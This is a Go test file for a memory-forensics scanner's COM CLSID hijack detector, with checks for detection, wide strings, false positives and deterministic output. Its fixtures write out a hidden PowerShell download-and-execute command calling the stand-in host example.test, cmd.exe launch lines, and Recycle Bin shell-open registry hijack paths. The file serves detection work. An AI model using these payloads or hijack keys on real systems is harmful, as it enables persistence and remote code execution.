package memscan

// Fixtures for COM CLSID shell command hijacking. Every GUID and every path
// here is invented; the Recycle Bin GUID is public Windows knowledge and the
// payloads name example.test, which cannot resolve.

import (
	"strings"
	"testing"

	"tracefall/internal/model"
)

const (
	guidRecycleBin  = `{645FF040-5081-101B-9F08-00AA002F954E}`
	guidControlPane = `{21EC2020-3AEA-1069-A2DD-08002B30309D}`
	guidUnknown     = `{AA11BB22-CC33-DD44-EE55-FF6677889900}`

	recycleKeyPath = `Software\Classes\CLSID\` + guidRecycleBin + `\shell\open\command`
	controlKeyPath = `Software\Classes\CLSID\` + guidControlPane + `\shell\open\command`
	unknownKeyPath = `Software\Classes\CLSID\` + guidUnknown + `\shell\open\command`
)

// comFixture builds a zero image with parts written at increasing offsets,
// separated by two NUL bytes: enough to end a printable run, and enough to
// keep a UTF-16LE string on its own phase when the parts are wide.
func comFixture(t *testing.T, parts ...[]byte) []byte {
	t.Helper()
	size := 0
	for _, p := range parts {
		size += len(p) + 2
	}
	size += 64
	img := imageBuffer(size, 0)
	off := 16
	for _, p := range parts {
		putAt(t, img, off, p)
		off += len(p) + 2
	}
	return img
}

func TestCOMHijack_RecycleBinShellCommandWithPayload(t *testing.T) {
	cmd := `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://example.test/p.ps1')"`
	img := comFixture(t, ascii(recycleKeyPath), ascii(cmd))
	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: int64(len(img))}}, baseOptions())

	hits := eventsOfType(evs, EventCOMHijack)
	if len(hits) != 1 {
		t.Fatalf("got %d COM hijack events, want 1", len(hits))
	}
	e := hits[0]
	if got := e.Extra["com_clsid"]; got != guidRecycleBin {
		t.Errorf("com_clsid = %q, want %q", got, guidRecycleBin)
	}
	if got := e.Extra["com_component"]; got != "Recycle Bin" {
		t.Errorf("com_component = %q, want %q", got, "Recycle Bin")
	}
	if got := e.Extra["com_suspicious"]; got != "true" {
		t.Errorf("com_suspicious = %q, want true", got)
	}
	if got := e.Extra["com_open_command"]; got != "true" {
		t.Errorf("com_open_command = %q, want true", got)
	}
	wantKey := `software\classes\clsid\` + guidRecycleBin + `\shell\open\command`
	if e.RegistryPath != wantKey {
		t.Errorf("RegistryPath = %q, want %q", e.RegistryPath, wantKey)
	}
	if _, ok := e.Extra["com_key_path_note"]; ok {
		t.Errorf("the hive root was contiguous, so no note should be emitted: %q", e.Extra["com_key_path_note"])
	}
	ev := e.Extra["com_execution_evidence"]
	for _, want := range []string{"download_command", "powershell_execution"} {
		if !strings.Contains(ev, want) {
			t.Errorf("com_execution_evidence = %q, want it to contain %q", ev, want)
		}
	}
	if got := e.Extra["claim_scope"]; got != "present_in_memory_at_acquisition" {
		t.Errorf("claim_scope = %q", got)
	}
	if e.Confidence <= 0 || e.Confidence > 1 {
		t.Errorf("confidence = %v, want a probability", e.Confidence)
	}
}

func TestCOMHijack_WideStringsAndKeyRoot(t *testing.T) {
	key := `\REGISTRY\USER\S-1-5-21-1111111111-2222222222-3333333333-1001\Software\Classes\CLSID\` +
		guidRecycleBin + `\shell\open\command`
	cmd := `cmd.exe /c "C:\Windows\Temp\svc.exe -k netsvcs"`
	img := comFixture(t, utf16le(key), utf16le(cmd))
	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: int64(len(img))}}, baseOptions())

	hits := eventsOfType(evs, EventCOMHijack)
	if len(hits) != 1 {
		t.Fatalf("got %d COM hijack events, want 1", len(hits))
	}
	e := hits[0]
	// The key path is lower-cased as it was found, and the GUID is reported
	// upper-case so one GUID has one spelling whatever its casing in memory.
	wantKey := `registry\user\s-1-5-21-1111111111-2222222222-3333333333-1001\software\classes\clsid\` +
		guidRecycleBin + `\shell\open\command`
	if e.RegistryPath != wantKey {
		t.Errorf("RegistryPath = %q, want %q", e.RegistryPath, wantKey)
	}
	if got := e.Extra["com_suspicious"]; got != "true" {
		t.Errorf("com_suspicious = %q, want true", got)
	}
	if got := e.Extra["com_execution_evidence"]; !strings.Contains(got, "cmd_execution") {
		t.Errorf("com_execution_evidence = %q, want cmd_execution", got)
	}

	// The wide command fragment beside the key is labelled with it.
	var labelled bool
	for _, f := range eventsOfType(evs, EventCommandFragment) {
		if f.Extra["com_clsid"] == guidRecycleBin && strings.Contains(f.CommandLine, "cmd.exe") {
			labelled = true
			if f.Extra["com_component"] != "Recycle Bin" {
				t.Errorf("fragment com_component = %q, want Recycle Bin", f.Extra["com_component"])
			}
		}
	}
	if !labelled {
		t.Errorf("no command fragment was labelled with the Recycle Bin CLSID; fragments: %v", commandSummaries(evs))
	}
}

// A stock shell CLSID with an ordinary command is recorded as an observation
// and explicitly not called suspicious. A reader needs to know what Windows
// would run, and the rule must have something to decline to escalate.
func TestCOMHijack_StockShellCLSIDIsNotSuspicious(t *testing.T) {
	img := comFixture(t, ascii(controlKeyPath), ascii(`rundll32.exe shell32.dll,Control_RunDLL`))
	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: int64(len(img))}}, baseOptions())

	hits := eventsOfType(evs, EventCOMHijack)
	if len(hits) != 1 {
		t.Fatalf("got %d COM hijack events, want 1", len(hits))
	}
	e := hits[0]
	if got := e.Extra["com_component"]; got != "Control Panel" {
		t.Errorf("com_component = %q, want Control Panel", got)
	}
	if got := e.Extra["com_suspicious"]; got != "false" {
		t.Errorf("com_suspicious = %q, want false: one weak signal is not a payload", got)
	}
	if got := e.Extra["com_execution_evidence"]; got != "script_lolbin" {
		t.Errorf("com_execution_evidence = %q, want script_lolbin", got)
	}
}

// An application CLSID with nothing executable beside it is not a shell
// hijack: thousands of them exist on every host, and claiming one is how a
// detector becomes noise.
func TestCOMHijack_OrdinaryCLSIDIsNotReported(t *testing.T) {
	img := comFixture(t, ascii(unknownKeyPath), ascii(`"C:\Program Files\Contoso\agent.exe"`))
	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: int64(len(img))}}, baseOptions())

	if hits := eventsOfType(evs, EventCOMHijack); len(hits) != 0 {
		t.Fatalf("got %d COM hijack events for an ordinary CLSID, want 0", len(hits))
	}
}

func TestCOMHijack_UnknownCLSIDWithPayload(t *testing.T) {
	img := comFixture(t, ascii(unknownKeyPath), ascii(`cmd.exe /c "C:\Users\Public\a.exe"`))
	_, evs := scanFixture(t, img, []Span{{Off: 0, Len: int64(len(img))}}, baseOptions())

	hits := eventsOfType(evs, EventCOMHijack)
	if len(hits) != 1 {
		t.Fatalf("got %d COM hijack events, want 1", len(hits))
	}
	e := hits[0]
	if got := e.Extra["com_clsid"]; got != guidUnknown {
		t.Errorf("com_clsid = %q, want %q", got, guidUnknown)
	}
	if _, ok := e.Extra["com_component"]; ok {
		t.Errorf("a CLSID with no documented shell component should not be named: %q", e.Extra["com_component"])
	}
	if got := e.Extra["com_suspicious"]; got != "true" {
		t.Errorf("com_suspicious = %q, want true", got)
	}
}

// The coverage event states how many records the pass produced, and the same
// image scanned twice produces the same records in the same order.
func TestCOMHijack_CountedOnCoverageAndDeterministic(t *testing.T) {
	img := comFixture(t,
		ascii(unknownKeyPath), ascii(`cmd.exe /c "C:\Users\Public\a.exe"`),
		ascii(controlKeyPath), ascii(`rundll32.exe shell32.dll,Control_RunDLL`),
	)
	spans := []Span{{Off: 0, Len: int64(len(img))}}
	_, first := scanFixture(t, img, spans, baseOptions())
	_, second := scanFixture(t, img, spans, baseOptions())

	key := func(e model.Event) string {
		return e.EventType + "|" + e.RegistryPath + "|" + e.Extra["com_suspicious"] + "|" + e.Extra["com_execution_evidence"]
	}
	if len(first) != len(second) {
		t.Fatalf("two scans of one image emitted %d and %d events", len(first), len(second))
	}
	for i := range first {
		if key(first[i]) != key(second[i]) {
			t.Fatalf("event %d differs between scans: %q vs %q", i, key(first[i]), key(second[i]))
		}
	}

	cov := findByExtra(t, first, "event_role", "coverage_summary")
	if got, want := cov.Extra["com_hijack_records"], itoa(int64(len(eventsOfType(first, EventCOMHijack)))); got != want {
		t.Errorf("com_hijack_records = %q, want %q", got, want)
	}
}

// commandSummaries renders the command fragments of a scan for a failure
// message without printing a whole event dump.
func commandSummaries(evs []model.Event) []string {
	var out []string
	for _, e := range eventsOfType(evs, EventCommandFragment) {
		out = append(out, e.CommandLine)
	}
	return out
}
